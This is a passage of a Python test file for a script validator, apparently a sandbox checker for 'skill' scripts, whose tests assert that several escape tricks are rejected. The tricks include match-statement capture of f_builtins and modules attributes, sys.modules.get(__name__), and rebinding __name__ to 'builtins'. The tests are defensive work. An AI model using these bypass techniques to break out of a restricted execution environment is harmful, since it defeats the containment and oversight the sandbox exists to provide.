    src = 'match x:\n    case object(f_builtins=b): pass'
    ok, findings = validate_skill_script("test.py", src)
    assert not ok
    assert any("f_builtins" in f or "match" in f.lower() for f in findings)


def test_rejects_match_class_modules():
    """case s(modules=m) is rejected."""
    src = 'match x:\n    case object(modules=m): pass'
    ok, findings = validate_skill_script("test.py", src)
    assert not ok
    assert any("modules" in f or "match" in f.lower() for f in findings)


def test_rejects_sys_modules_get_name():
    """sys.modules.get(__name__) is now refused (no exemption)."""
    src = 'import sys\nsys.modules.get(__name__)'
    ok, findings = validate_skill_script("test.py", src)
    assert ok is False, findings
    assert any("sys.modules" in f for f in findings), findings


def test_rejects_globals_dunder_name_rebind():
    """globals()["__name__"] = "builtins"; sys.modules.get(__name__) is refused."""
    src = 'import sys\nglobals()["__name__"] = "builtins"\nsys.modules.get(__name__)'
    ok, findings = validate_skill_script("test.py", src)
    assert ok is False, findings
    assert any("sys.modules" in f for f in findings), findings
